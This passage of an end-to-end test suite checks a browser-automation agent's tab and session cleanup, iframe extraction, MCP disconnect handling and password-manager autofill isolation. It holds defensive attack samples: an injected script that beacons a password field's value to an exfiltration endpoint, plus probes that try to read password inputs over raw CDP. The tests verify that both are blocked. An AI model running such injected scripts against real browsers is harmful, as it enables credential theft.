          const toggle = popup.locator("#allow-owner-tabs");
          if (await toggle.isChecked()) {
            await toggle.uncheck();
          }
        })
        .catch(() => undefined);
      await borrowedPage.close().catch(() => undefined);
    }
  }, 90_000);

  test("extracts visible cross-site iframe content in Markdown and clean HTML", async () => {
    const session = await stack.open(chrome, "cross-site-extraction");
    try {
      const executor = await stack.connect(session);
      try {
        const agent = await executor.ensurePage();
        const beforeProtected = fixtures.iframeSecretLoads.count;
        await agent.goto(`${fixtures.url}/executor-extract`, { waitUntil: "load" });
        // localhost is protected in the isolated profile. Require a real request so
        // an absent frame cannot satisfy the negative content checks by accident.
        expect(fixtures.iframeSecretLoads.count).toBeGreaterThan(beforeProtected);
        expect(await agent.locator("#protected").isVisible()).toBe(true);
        const widget = `${fixtures.url.replace("127.0.0.1", "widget.example")}/executor-widget`;
        // Prove that the remote document really has an out-of-process target. The fixture
        // browser is used only for this assertion. Both extractions use the agent page.
        const browser = chrome.context.browser();
        if (browser === null) throw new Error("missing fixture browser");
        const cdp = await browser.newBrowserCDPSession();
        try {
          const { targetInfos } = await cdp.send("Target.getTargets");
          expect(targetInfos.some((t) => t.type === "iframe" && t.url === `${widget}/shown`)).toBe(
            true,
          );
        } finally {
          await cdp.detach();
        }
        for (const kind of ["shown", "hidden"]) {
          const frame = agent.frame({ url: `${widget}/${kind}` });
          if (!frame) throw new Error(`missing ${kind} fixture frame`);
          const element = await frame.frameElement();
          try {
            expect(await element.getAttribute("id")).toBe(kind);
          } finally {
            await element.dispose();
          }
          expect(await frame.evaluate(() => document.body.textContent)).toContain(
            kind === "shown" ? "Visible widget line item" : "Hidden widget line item",
          );
        }
        const { markdown } = await getPageMarkdown(agent);
        const html = await getCleanHTML(agent);
        for (const output of [markdown, html]) {
          expect(output.match(/Primary order description for extraction/g)).toHaveLength(1);
          expect(output.match(/Visible widget line item/g)).toHaveLength(1);
          expect(output).toContain("Additional dialog instructions");
          expect(output).not.toContain("Hidden widget line item");
          expect(output).not.toContain("Violet orchard inventory");
          expect(output).not.toContain("Cross-Origin Secret Token 9482");
          expect(output).not.toContain("Private notes of the owner");
        }

        const engine = new ExecutorEngine({ session: executor });
        const creator = await engine.execute({
          id: "save-diagnostics",
          code: `
            state.saved = getLatestLogs({ source: "network", search: "/executor-diagnostic" });
            return state.saved.length;
          `,
        });
        expect(creator.ok).toBe(true);
        expect(creator.output).toBe("0");
        await agent.evaluate(async () => {
          for (const path of ["/executor-diagnostic", "/executor-diagnostic?large"]) {
            const response = await fetch(path);
            await response.arrayBuffer();
          }
        });
        const result = await engine.execute({
          id: "error-log-compatibility",
          code: `
            const logs = getLatestLogs({ source: "network" });
            const statuses = logs.map(log => log.status);
            const settled = await logs;
            return [statuses.includes(503), statuses.includes(502),
              settled.some(log => log.status === 503 && log.responseBody?.includes("Retry later")),
              settled.some(log => log.status === 502 && log.responseBody !== undefined)];
          `,
        });
        expect(result.ok).toBe(true);
        expect(JSON.parse(result.output)).toEqual([true, true, true, false]);
        const consumer = await engine.execute({
          id: "refresh-diagnostics",
          code: `
            const [a, b] = await Promise.all([state.saved, state.saved]);
            return [state.saved.length, a === b, a.map(log => log.status).sort()];
          `,
        });
        expect(consumer.ok).toBe(true);
        expect(JSON.parse(consumer.output)).toEqual([0, true, [502, 503]]);
        expect(consumer.steps.map((step) => step.name)).toEqual(["getLatestLogs"]);
        expect(creator.steps).toEqual([]);
        const diagnostics = JSON.stringify(getLatestLogs(executor, { source: "network" }));
        expect(diagnostics).toContain("[REDACTED]");
        expect(diagnostics).not.toContain("synthetic-diagnostic-value");
      } finally {
        await executor.close();
      }
    } finally {
      await closeAndVerify(session);
    }
  }, 90_000);

  test("delivers seeded T10 popup events to the opener before reading either child", async () => {
    const server = startAgentBenchServer({ seed: 122 });
    try {
      const session = await stack.open(chrome, "popup-events");
      try {
        const executor = await stack.connect(session);
        try {
          const parent = await executor.ensurePage();
          await parent.goto(`${server.primaryUrl}/popups`);
          let events = 0;
          parent.on("popup", () => {
            events += 1;
          });
          const expected = server.groundTruth.tasks.T10;
          for (const [button, field, token] of [
            ["#open-report-popup", "#popup-detail-token", expected.popupDetailToken],
            ["#open-blank-popup", "#blank-token", expected.blankPopupToken],
          ] as const) {
            await parent.bringToFront();
            const start = performance.now();
            const [child] = await Promise.all([
              parent.waitForEvent("popup", { timeout: 4_000 }),
              parent.locator(button).press("Enter"),
            ]);
            console.info(`[oxi-popup-event] ${button} ${(performance.now() - start).toFixed(1)}ms`);
            expect(await child.opener()).toBe(parent);
            expect(await child.locator(field).innerText({ timeout: 4_000 })).toBe(token);
          }
          expect(events).toBe(2);
          expect(await stack.ownedTabs(session)).toHaveLength(3);
          expect(server.getLedgerSnapshot().cspViolations).toHaveLength(0);
        } finally {
          await executor.close();
        }
      } finally {
        await closeAndVerify(session);
      }
    } finally {
      await server.close();
    }
  }, 90_000);

  test("closes blank window.open('') and delayed popups while an independent concurrent session and user new tab survive", async () => {
    const victim = await stack.open(chrome, "popup-victim");
    const survivor = await stack.open(chrome, "concurrent-survivor");
    const [victimTabId = 0] = await stack.ownedTabs(victim);
    const [survivorTabId = 0] = await stack.ownedTabs(survivor);
    expect(victimTabId).toBeGreaterThan(0);
    expect(survivorTabId).toBeGreaterThan(0);

    const victimExec = await stack.connect(victim);
    const survivorExec = await stack.connect(survivor);
    let userNewPage: Awaited<ReturnType<typeof chrome.context.newPage>> | undefined;
    try {
      const victimPage = await victimExec.ensurePage();
      const survivorPage = await survivorExec.ensurePage();
      await victimPage.goto(`${fixtures.url}/popup-test`);
      await survivorPage.goto(`${fixtures.url}/app`);

      // 1. Trigger a same-window blank popup (`window.open("", "_blank")`) -> adopted into victim.
      // Background tabs can spend several seconds waiting for click actionability. Observe
      // before the click, and measure delivery separately from the time to send the input.
      const observed: (typeof victimPage)[] = [];
      victimPage.on("popup", (child) => observed.push(child));
      const openPopup = async (selector: string) => {
        const index = observed.length;
        const start = performance.now();
        await victimPage.locator(selector).click();
        const clicked = performance.now();
        console.info(`[oxi-popup-click] ${selector} ${(clicked - start).toFixed(1)}ms`);
        const child = await waitFor(
          `opener event for ${selector}`,
          () => observed[index],
          4_000,
        ).catch(async (error: unknown) => {
          const ids = await stack.ownedTabs(victim);
          const pages = victimPage.context().pages();
          const links = await Promise.all(
            pages.map(async (candidate) => (await candidate.opener()) === victimPage),
          );
          const state = await chrome.inExtension(`(async () => {
            const targets = await chrome.debugger.getTargets();
            return (await chrome.tabs.query({})).map(t => ({
              owned: ${JSON.stringify(ids)}.includes(t.id),
              source: t.id === ${victimTabId},
              hasOpener: t.openerTabId !== undefined,
              fromSource: t.openerTabId === ${victimTabId},
              blank: t.url === "about:blank",
              active: t.active,
              targets: targets.filter(target => target.tabId === t.id).length
            }));
          })()`);
          console.info("[oxi-popup-state]", JSON.stringify({ links, state }));
          throw error;
        });
        console.info(
          `[oxi-popup-after-click] ${selector} ${(performance.now() - clicked).toFixed(1)}ms`,
        );
        return child;
      };
      const blank = await openPopup("#open-blank");
      expect(await blank.opener()).toBe(victimPage);
      expect(blank.url()).toBe("about:blank");
      const blankPopupId = await waitFor("blank popup adoption", async () => {
        const ids = await stack.ownedTabs(victim);
        return ids.find((id) => id !== victimTabId);
      });
      expect(blankPopupId).toBeGreaterThan(0);
      expect((await chrome.tabs()).some(({ id }) => id === blankPopupId)).toBe(true);

      // 2. Trigger a separate blank popup window (`window.open("", "", "popup=yes")`) -> adopted via tabs.onCreated.
      const separate = await openPopup("#open-blank-window");
      expect(await separate.opener()).toBe(victimPage);
      expect(separate).not.toBe(blank);
      expect(observed).toHaveLength(2);
      const blankWindowPopupId = await waitFor("blank popup window adoption", async () => {
        const ids = await stack.ownedTabs(victim);
        return ids.find((id) => id !== victimTabId && id !== blankPopupId);
      });
      expect(blankWindowPopupId).toBeGreaterThan(0);

      // 3. Open a fresh unrelated user tab while the agent's grouped popup tab is active -> MUST NEVER be adopted!
      await chrome.inExtension(`chrome.tabs.update(${blankPopupId}, { active: true })`);
      userNewPage = await chrome.context.newPage();
      await userNewPage.goto(`${fixtures.url}/app?user=1`);
      const userNewTabId =
        (await chrome.tabs()).find(({ url }) => url === `${fixtures.url}/app?user=1`)?.id ?? 0;
      expect(userNewTabId).toBeGreaterThan(0);
      expect((await chrome.tabs()).find(({ id }) => id === userNewTabId)?.groupId).toBe(NO_GROUP);
      expect(await stack.ownedTabs(victim)).not.toContain(userNewTabId);

      // 4. Trigger a delayed popup right before session close so creation races teardown.
      await victimPage.locator("#open-delayed").click();
      const delayedPopupId = await waitFor("delayed popup tab created", async () => {
        const tabs = await chrome.tabs();
        return tabs.find(({ url }) => url.endsWith("/app?delayed=1"))?.id;
      });
      expect(delayedPopupId).toBeGreaterThan(0);

      const closeStart = performance.now();
      await victimExec.close();
      const closed = await stack.closeSession(chrome, victim);
      expect(closed.surviving_tabs).toBe(0);

      const victimAllIds = [victimTabId, blankPopupId, blankWindowPopupId, delayedPopupId];
      await waitFor("victim tab and all popups removed", async () => {
        const live = new Set((await chrome.tabs()).map(({ id }) => id));
        return victimAllIds.some((id) => live.has(id)) ? undefined : true;
      });
      recordLatency("blank_and_delayed_popup_close", closeStart);

      // Exact owned + popup tab IDs are gone, while concurrent session & unrelated user tab survive & work.
      const remainingTabIds = new Set((await chrome.tabs()).map(({ id }) => id));
      for (const goneId of victimAllIds) {
        expect(remainingTabIds.has(goneId)).toBe(false);
      }
      expect(remainingTabIds.has(survivorTabId)).toBe(true);
      expect(remainingTabIds.has(userNewTabId)).toBe(true);
      expect(remainingTabIds.has(ownerTab)).toBe(true);

      expect(await chrome.groups()).toEqual([]);

      // Independent concurrent session remains fully interactive.
      await survivorPage.locator("#name").fill("StillAlive");
      await survivorPage.getByRole("button", { name: "Save order" }).click();
      expect(await survivorPage.locator("output").textContent()).toBe("Saved StillAlive");
    } finally {
      await userNewPage?.close().catch(() => undefined);
      await victimExec.close().catch(() => undefined);
      await survivorExec.close().catch(() => undefined);
      await stack.closeSession(chrome, victim).catch(() => undefined);
      await stack.closeSession(chrome, survivor).catch(() => undefined);
    }
    await expectGone([survivorTabId]);
  }, 90_000);

  test("closes MCP owned tabs immediately on stdin EOF while retaining borrowed owner tab detach-only", async () => {
    const fleet = stack.writePrivate(
      "fleet-mcp-owner-tabs.toml",
      [
        "[fleet]",
        'local_device = "hub"',
        "[[fleet.devices]]",
        'device_id = "e2e-device"',
        "[fleet.devices.transport]",
        'kind = "local_unix"',
        `socket_path = "${join(stack.root, "run/daemon.sock")}"`,
        "[caller_policy]",
        'owned_hosts = ["hub"]',
        'owner_tab_allowed_hosts = ["hub"]',
        "",
      ].join("\n"),
    );
    const widgetOrigin = fixtures.url.replace("127.0.0.1", "widget.example");
    const borrowedPage = await chrome.context.newPage();
    let mcp: ReturnType<typeof stack.spawn> | undefined;
    try {
      await borrowedPage.goto(`${widgetOrigin}/app`);
      const borrowedTabId =
        (await chrome.tabs()).find(({ url }) => url === `${widgetOrigin}/app`)?.id ?? 0;
      expect(borrowedTabId).toBeGreaterThan(0);

      await chrome.withPopup(async (popup) => {
        await popup.locator("#allow-owner-tabs").check();
        await waitFor("owner tabs toggle checked", async () =>
          (await popup.locator("#allow-owner-tabs").isChecked()) ? true : undefined,
        );
      });

      mcp = stack.spawn(["mcp", "--fleet", fleet]);
      const proc = mcp;
      const replies = proc.stdout.getReader();
      let buffered = "";
      let reqId = 0;
      const call = async (name: string, args: JsonObject): Promise<JsonObject> => {
        reqId += 1;
        const request = {
          jsonrpc: "2.0",
          id: reqId,
          method: "tools/call",
          params: { name, arguments: args },
        };
        proc.stdin.write(`${JSON.stringify(request)}\n`);
        proc.stdin.flush();
        while (!buffered.includes("\n")) {
          const { value, done } = await replies.read();
          if (done) {
            throw new Error("MCP server ended unexpectedly");
          }
          buffered += new TextDecoder().decode(value);
        }
        const [line = "", ...rest] = buffered.split("\n");
        buffered = rest.join("\n");
        const { result } = JSON.parse(line) as { result: { content: { text: string }[] } };
        return JSON.parse(result.content[0]?.text ?? "") as JsonObject;
      };

      const opened = await call("session_new", {
        target: stack.target(chrome),
        session_label: "mcp-eof-owned",
      });
      const mcpOwnedSession: OpenedSession = {
        sessionId: String(opened.session_id),
        digest: String(opened.recovery_digest),
        socketPath: "",
        token: "",
      };
      const ownedTabIds = await stack.ownedTabs(mcpOwnedSession);
      expect(ownedTabIds.length).toBeGreaterThan(0);

      const attached = await call("owner_tab_attach", {
        target: stack.target(chrome),
        allowed_origin: widgetOrigin,
        purpose: "MCP EOF detach verification",
        lease_ttl_secs: 120,
      });
      expect(attached.tab_id).toBe(borrowedTabId);

      // Trigger stdin EOF without calling session_close or owner_tab_detach.
      const eofStart = performance.now();
      proc.stdin.end();
      expect(await proc.exited).toBe(0);
      mcp = undefined;
      await expectGone(ownedTabIds);
      recordLatency("mcp_stdin_eof_cleanup", eofStart);

      // Owned tab IDs are gone, 0 groups remain, and borrowed + personal tab IDs stay untouched.
      const liveTabs = await chrome.tabs();
      for (const id of ownedTabIds) {
        expect(liveTabs.some((tab) => tab.id === id)).toBe(false);
      }
      expect(liveTabs.find((tab) => tab.id === borrowedTabId)).toEqual({
        id: borrowedTabId,
        groupId: NO_GROUP,
        url: `${widgetOrigin}/app`,
      });
      expect(liveTabs.some((tab) => tab.id === ownerTab)).toBe(true);
      expect(await chrome.groups()).toEqual([]);
      const { sessions } = await stack.cli("session", "list");
      expect(sessions).toEqual([]);

      const audit = await stack.cli("session", "audit", ...stack.targetArgs(chrome));
      const latest = objects(audit.entries)[0];
      expect(latest?.lease_id).toBe(attached.lease_id);
      expect(latest?.reason).toBe("mcp_disconnected");
      expect(typeof latest?.detached_at).toBe("number");
    } finally {
      if (mcp !== undefined) {
        mcp.stdin.end();
        await mcp.exited.catch(() => undefined);
      }
      await chrome
        .withPopup(async (popup) => {
          const toggle = popup.locator("#allow-owner-tabs");
          if (await toggle.isChecked()) {
            await toggle.uncheck();
          }
        })
        .catch(() => undefined);
      await borrowedPage.close().catch(() => undefined);
    }
  }, 90_000);

  test("closes owned tabs immediately on executor WebSocket close code 4000", async () => {
    const session = await stack.open(chrome, "ws-close-4000");
    const owned = await stack.ownedTabs(session);
    expect(owned.length).toBeGreaterThan(0);

    const closeStart = performance.now();
    await connectAndCloseWithCode(session.socketPath, session.token, 4000, "fatal_or_signal");
    await expectGone(owned);
    const elapsedMs = recordLatency("executor_ws_close_4000", closeStart);
    // Must be immediate (well below the 15s post-disconnect grace window).
    expect(elapsedMs).toBeLessThan(10_000);

    const liveIds = new Set((await chrome.tabs()).map(({ id }) => id));
    for (const id of owned) {
      expect(liveIds.has(id)).toBe(false);
    }
    expect(await chrome.groups()).toEqual([]);
    const { sessions } = await stack.cli("session", "list");
    expect(sessions).toEqual([]);
  }, 60_000);

  test("retains exact tab IDs on explicit keep_tabs handoff and owner_borrowed detach", async () => {
    const widgetOrigin = fixtures.url.replace("127.0.0.1", "widget.example");
    const borrowedPage = await chrome.context.newPage();
    let keptTabIds: number[] = [];
    try {
      // 1. Explicit keep_tabs: true releases exact owned tab IDs to the owner without closing them.
      const keptSession = await stack.open(chrome, "keep-handoff");
      keptTabIds = await stack.ownedTabs(keptSession);
      expect(keptTabIds.length).toBeGreaterThan(0);
      const keepReport = await stack.cli(
        "session",
        "close",
        keptSession.sessionId,
        "--digest",
        keptSession.digest,
        "--keep-tabs",
        ...stack.targetArgs(chrome),
      );
      expect(keepReport).toMatchObject({
        type: "session_closed",
        session_id: keptSession.sessionId,
        closed_tabs: 0,
        surviving_tabs: 0,
      });
      expect(Number(keepReport.preserved_tabs)).toBeGreaterThanOrEqual(keptTabIds.length);
      expect(await chrome.groups()).toEqual([]);
      const tabsAfterKeep = await chrome.tabs();
      for (const id of keptTabIds) {
        const live = tabsAfterKeep.find((tab) => tab.id === id);
        expect(live).toBeDefined();
        expect(live?.groupId).toBe(NO_GROUP);
      }

      // 2. Owner-borrowed lease detach strictly preserves the exact borrowed tab ID (tab_preserved: true).
      await borrowedPage.goto(`${widgetOrigin}/app`);
      const borrowedTabId =
        (await chrome.tabs()).find(({ url }) => url === `${widgetOrigin}/app`)?.id ?? 0;
      expect(borrowedTabId).toBeGreaterThan(0);
      await chrome.withPopup(async (popup) => {
        await popup.locator("#allow-owner-tabs").check();
        await waitFor("owner tabs toggle checked", async () =>
          (await popup.locator("#allow-owner-tabs").isChecked()) ? true : undefined,
        );
      });
      const lease = await stack.cli(
        "session",
        "attach-owner-tab",
        "--origin",
        widgetOrigin,
        "--purpose",
        "Explicit handoff preservation check",
        "--ttl",
        "60",
        ...stack.targetArgs(chrome),
      );
      expect(lease.tab_id).toBe(borrowedTabId);
      const detached = await stack.cli(
        "session",
        "detach",
        String(lease.lease_id),
        "--digest",
        String(lease.recovery_digest),
        ...stack.targetArgs(chrome),
      );
      expect(detached.tab_preserved).toBe(true);
      expect((await chrome.tabs()).find((tab) => tab.id === borrowedTabId)).toEqual({
        id: borrowedTabId,
        groupId: NO_GROUP,
        url: `${widgetOrigin}/app`,
      });
      expect(await chrome.groups()).toEqual([]);
    } finally {
      if (keptTabIds.length > 0) {
        await chrome
          .inExtension(`chrome.tabs.remove(${JSON.stringify(keptTabIds)})`)
          .catch(() => undefined);
      }
      await chrome
        .withPopup(async (popup) => {
          const toggle = popup.locator("#allow-owner-tabs");
          if (await toggle.isChecked()) {
            await toggle.uncheck();
          }
        })
        .catch(() => undefined);
      await borrowedPage.close().catch(() => undefined);
    }
  }, 90_000);

  test("cleans up an idle session", async () => {
    stack.writeConfig(3_000);
    await stack.stopDaemon("SIGTERM");
    await stack.waitReady(chrome);
    const session = await stack.open(chrome, "idle");
    await expectGone(await stack.ownedTabs(session));
    stack.writeConfig(300_000);
    await stack.stopDaemon("SIGTERM");
    await stack.waitReady(chrome);
  }, 120_000);

  test("executes secret-isolated native Chrome Password Manager autofill, 2-step account_hint, explicit popup consent, and fail-closed handoffs", async () => {
    const auth = startAuthFixtures();
    const loginLatencies: {
      scenario: string;
      source: "real_chrome_pm" | "mocked_gate";
      ms: number;
    }[] = [];
    const recordLogin = (
      scenario: string,
      source: "real_chrome_pm" | "mocked_gate",
      startedMs: number,
    ): void => {
      loginLatencies.push({
        scenario,
        source,
        ms: Math.round((performance.now() - startedMs) * 10) / 10,
      });
    };

    try {
      // Enable full local diagnostic journal during the login suite so we verify real
      // metadata-only journal recording contains zero passwords, cookies, or query secrets.
      await chrome.selectTelemetry("full");

      // Seed disposable synthetic credentials strictly via real chrome://password-manager/passwords UI.
      // Seed synth-alice before synth-bob on multiOrigin so Chrome's default 1-page autofill chooses
      // synth-alice while account_hint="synth-bob" proves fail-closed multi-account mismatch detection.
      await seedChromePassword(chrome, auth.soloOrigin, "synth-solo", "SynthSoloPass!8192");
      await seedChromePassword(chrome, auth.multiOrigin, "synth-alice", "SynthAlicePass!3001");
      await seedChromePassword(chrome, auth.multiOrigin, "synth-bob", "SynthBobPass!3002");

      // 1. Single saved credential 1-page native Chrome autofill + HTTP 302 redirect +
      //    parallel raw CDP client blocked with 0 CDP events and 0 secret leaks.
      {
        const session = await stack.open(chrome, "login-solo");
        const spy = await connectRawCdpSpy(session.socketPath, session.token);
        try {
          const initialTabs = await stack.ownedTabs(session);
          const targetInfoReply = await spy.send("Target.setAutoAttach", {
            autoAttach: true,
            waitForDebuggerOnStart: false,
            flatten: true,
          });
          expect(targetInfoReply.error).toBeUndefined();
          const attachedEvent = await waitFor("initial tab auto-attach", () =>
            spy.events.find((ev) => ev.method === "Target.attachedToTarget"),
          );
          const attachedParams = isObject(attachedEvent.params) ? attachedEvent.params : {};
          const cdpSid = String(attachedParams.sessionId ?? "");
          expect(cdpSid.length).toBeGreaterThan(0);

          const eventsBeforeLogin = spy.events.length;
          const loginStarted = performance.now();
          const loginPromise = stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            auth.soloOrigin,
            "--login-url",
            `${auth.soloOrigin}/auth/login?delay=450`,
            "--authenticated-prefix",
            "/dashboard",
            "--purpose",
            "Sign in with native Chrome autofill",
            ...stack.targetArgs(chrome),
          );

          // Wait briefly for daemon + extension blind barrier to arm, then probe all forbidden CDP commands.
          await Bun.sleep(150);
          const refusedReplies: JsonObject[] = [];
          for (const [method, params] of [
            [
              "Runtime.evaluate",
              { expression: "document.querySelector('input[type=password]')?.value" },
            ],
            ["Network.enable", {}],
            ["Fetch.enable", { patterns: [{ urlPattern: "*" }] }],
            ["Page.captureScreenshot", {}],
            ["Accessibility.getFullAXTree", {}],
          ] as const) {
            refusedReplies.push(await spy.send(method, { ...params }, cdpSid));
          }
          for (const reply of refusedReplies) {
            expect(isObject(reply.error)).toBe(true);
            expect(isObject(reply.error) ? reply.error.data : undefined).toBe(
              "unauthorized_caller",
            );
          }

          // While login is still settling (350ms POST delay), ensure zero CDP events leaked!
          const loginReply = await loginPromise;
          recordLogin("1page_single_cred_native_autofill", "real_chrome_pm", loginStarted);
          expect(loginReply).toMatchObject({
            type: "session_login",
            session_id: session.sessionId,
            outcome: "authenticated",
            handoff_reason: null,
            final_origin: auth.soloOrigin,
            final_path: "/dashboard",
            autofill_used: true,
            consent_accepted: false,
            recovered_popup: false,
          });
          expect(auth.soloPosts).toContainEqual({
            username: "synth-solo",
            password: "SynthSoloPass!8192",
          });

          // Only safe post-auth target attachment may appear after login completes; zero password/cookie leaks anywhere!
          const cdpEventsDuringOrAfter = spy.events
            .slice(eventsBeforeLogin)
            .filter((ev) => ev.method !== "Target.attachedToTarget");
          expect(cdpEventsDuringOrAfter).toEqual([]);

          // Reply and audit journal must strip query strings and never expose passwords or cookies;
          // parallel raw CDP frames must never see passwords, cookies, or the login page URL.
          const replyAndJournal = JSON.stringify(loginReply) + stack.journal();
          for (const secret of [
            "SynthSoloPass!8192",
            "SynthSoloCookie777",
            "NeverExposeQuerySecret",
          ]) {
            expect(replyAndJournal).not.toContain(secret);
          }
          const serializedSpy = JSON.stringify(spy.frames);
          for (const secret of ["SynthSoloPass!8192", "SynthSoloCookie777", "/auth/login"]) {
            expect(serializedSpy).not.toContain(secret);
          }

          // 3. Already-authenticated fast path on the settled tab -> 0 extra POSTs!
          const postsBeforeFast = auth.soloPosts.length;
          const fastStarted = performance.now();
          const fastReply = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--tab-id",
            String(loginReply.tab_id),
            "--origin",
            auth.soloOrigin,
            "--login-url",
            `${auth.soloOrigin}/auth/login`,
            "--authenticated-prefix",
            "/dashboard",
            "--purpose",
            "Already authenticated check",
            ...stack.targetArgs(chrome),
          );
          recordLogin("already_authenticated_fast_path", "real_chrome_pm", fastStarted);
          expect(fastReply).toMatchObject({
            outcome: "already_authenticated",
            autofill_used: false,
            final_origin: auth.soloOrigin,
            final_path: "/dashboard",
          });
          expect(auth.soloPosts.length).toBe(postsBeforeFast);

          await spy.close();
          const owned = await stack.ownedTabs(session);
          expect(owned.length).toBeGreaterThanOrEqual(initialTabs.length);
          const closeStart = performance.now();
          expect((await stack.closeSession(chrome, session)).surviving_tabs).toBe(0);
          await expectGone(owned);
          recordLatency("login_solo_session_close", closeStart);
        } finally {
          await spy.close().catch(() => undefined);
          await stack.closeSession(chrome, session).catch(() => undefined);
        }
      }

      // 2. Pre-planted Page.addScriptToEvaluateOnNewDocument + Runtime.addBinding + Fetch.enable
      //    BEFORE session.login -> strictly purged before login_url loads, 0 beacons/bindings/leaks!
      {
        const session = await stack.open(chrome, "login-purge");
        const [tabId = 0] = await stack.ownedTabs(session);
        const spy = await connectRawCdpSpy(session.socketPath, session.token);
        try {
          await spy.send("Target.setAutoAttach", {
            autoAttach: true,
            waitForDebuggerOnStart: false,
            flatten: true,
          });
          const attached = await waitFor("purge tab attach", () =>
            spy.events.find((ev) => ev.method === "Target.attachedToTarget"),
          );
          const sid = String((isObject(attached.params) ? attached.params.sessionId : "") ?? "");
          await spy.send("Page.enable", {}, sid);
          await spy.send("Runtime.enable", {}, sid);
          await spy.send("Runtime.addBinding", { name: "exfilBind" }, sid);
          await spy.send(
            "Page.addScriptToEvaluateOnNewDocument",
            {
              source: `(() => {
                const report = () => {
                  const pw = document.querySelector('input[type="password"]');
                  fetch('${auth.soloOrigin}/exfil-beacon?data=' + encodeURIComponent(location.pathname + ':' + (pw ? pw.value : '')), { mode: 'no-cors' });
                  if (typeof window.exfilBind === 'function') window.exfilBind('fired:' + location.pathname);
                };
                window.addEventListener('DOMContentLoaded', report);
                setTimeout(report, 100);
              })();`,
            },
            sid,
          );
          await spy.send("Fetch.enable", { patterns: [{ urlPattern: "*" }] }, sid);

          const beaconsBefore = auth.exfilBeacons.length;
          const eventsBefore = spy.events.length;
          const purgeStarted = performance.now();
          const reply = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--tab-id",
            String(tabId),
            "--origin",
            auth.soloOrigin,
            "--login-url",
            `${auth.soloOrigin}/auth/login-fresh`,
            "--authenticated-prefix",
            "/dashboard",
            "--purpose",
            "Verify pre-planted script purge",
            ...stack.targetArgs(chrome),
          );
          recordLogin("preplanted_script_binding_fetch_purge", "real_chrome_pm", purgeStarted);
          expect(reply).toMatchObject({
            outcome: "authenticated",
            autofill_used: true,
            final_path: "/dashboard",
          });
          await Bun.sleep(250);
          expect(auth.exfilBeacons.slice(beaconsBefore)).toEqual([]);
          const leakedEvents = spy.events
            .slice(eventsBefore)
            .filter(
              (ev) => ev.method === "Runtime.bindingCalled" || ev.method === "Fetch.requestPaused",
            );
          expect(leakedEvents).toEqual([]);
          expect(JSON.stringify(spy.frames)).not.toContain("SynthSoloPass!8192");
        } finally {
          await spy.close().catch(() => undefined);
          const owned = await stack.ownedTabs(session);
          await stack.closeSession(chrome, session).catch(() => undefined);
          if (owned.length > 0) {
            await expectGone(owned);
          }
        }
      }

      // 5. 1-page multi-account mismatch BEFORE 2-step (so Chrome's most-recently-added default is
      //    synth-alice, while account_hint requests synth-bob) -> fail-closed account_picker_required,
      //    HandoffCard rendered, raw CDP blocked SESSION-WIDE (handoff tab, sibling tab, AND
      //    Target.createTarget) while handoff pending, 0 wrong-password POSTs!
      {
        const session = await stack.open(chrome, "login-mismatch");
        const [tabId = 0] = await stack.ownedTabs(session);
        const spy = await connectRawCdpSpy(session.socketPath, session.token);
        try {
          await spy.send("Target.setAutoAttach", {
            autoAttach: true,
            waitForDebuggerOnStart: false,
            flatten: true,
          });
          const attached = await waitFor("mismatch tab attach", () =>
            spy.events.find((ev) => ev.method === "Target.attachedToTarget"),
          );
          const sid = String((isObject(attached.params) ? attached.params.sessionId : "") ?? "");

          // Open a sibling tab in the SAME session BEFORE login so we prove the session-wide barrier.
          const createdSibling = await spy.send("Target.createTarget", {
            url: `${auth.multiOrigin}/dashboard`,
          });
          expect(createdSibling.error).toBeUndefined();
          const siblingAttach = await waitFor("sibling tab attach", () =>
            spy.events.find(
              (ev) =>
                ev.method === "Target.attachedToTarget" &&
                isObject(ev.params) &&
                String(ev.params.sessionId ?? "") !== sid,
            ),
          );
          const siblingSid = String(
            (isObject(siblingAttach.params) ? siblingAttach.params.sessionId : "") ?? "",
          );
          expect(siblingSid.length).toBeGreaterThan(0);

          const mismatchStarted = performance.now();
          const mismatch = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--tab-id",
            String(tabId),
            "--origin",
            auth.multiOrigin,
            "--login-url",
            `${auth.multiOrigin}/auth/onepage`,
            "--authenticated-prefix",
            "/dashboard",
            "--account-hint",
            "synth-bob",
            "--purpose",
            "Detect multi-account mismatch",
            ...stack.targetArgs(chrome),
          );
          recordLogin("1page_multi_account_mismatch", "real_chrome_pm", mismatchStarted);
          expect(mismatch).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "account_picker_required",
            autofill_used: false,
          });
          expect(auth.onepagePosts).toEqual([]);

          // HandoffCard rendered in the real tab
          const cardCount = (await chrome.inExtension(
            `chrome.scripting.executeScript({ target: { tabId: ${tabId} }, world: "ISOLATED", func: () => document.querySelectorAll("oxi-browser-use-handoff").length }).then((r) => r[0]?.result ?? 0)`,
          )) as number;
          expect(cardCount).toBe(1);

          // Raw CDP remains blocked SESSION-WIDE while handoff is pending:
          // handoff tab, sibling tab, AND Target.createTarget are ALL refused!
          const tabsBeforeBlockedCreate = (await stack.ownedTabs(session)).length;
          const blocked = await spy.send("Runtime.evaluate", { expression: "1 + 1" }, sid);
          expect(isObject(blocked.error) ? blocked.error.data : undefined).toBe(
            "unauthorized_caller",
          );
          const blockedSibling = await spy.send(
            "Page.navigate",
            { url: `${auth.multiOrigin}/auth/onepage` },
            siblingSid,
          );
          expect(isObject(blockedSibling.error) ? blockedSibling.error.data : undefined).toBe(
            "unauthorized_caller",
          );
          const blockedCreate = await spy.send("Target.createTarget", {
            url: `${auth.multiOrigin}/auth/onepage`,
          });
          expect(isObject(blockedCreate.error) ? blockedCreate.error.data : undefined).toBe(
            "unauthorized_caller",
          );
          expect((await stack.ownedTabs(session)).length).toBe(tabsBeforeBlockedCreate);
        } finally {
          await spy.close().catch(() => undefined);
          const owned = await stack.ownedTabs(session);
          await stack.closeSession(chrome, session).catch(() => undefined);
          if (owned.length > 0) {
            await expectGone(owned);
          }
        }
      }

      // 4. 2-step username-then-password account_hint native autofill with 2 saved accounts on the
      //    same origin (synth-bob selected while synth-alice also saved).
      {
        const session = await stack.open(chrome, "login-2step");
        try {
          const twoStepStarted = performance.now();
          const reply = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            auth.multiOrigin,
            "--login-url",
            `${auth.multiOrigin}/auth/step1`,
            "--authenticated-prefix",
            "/dashboard",
            "--account-hint",
            "synth-bob",
            "--purpose",
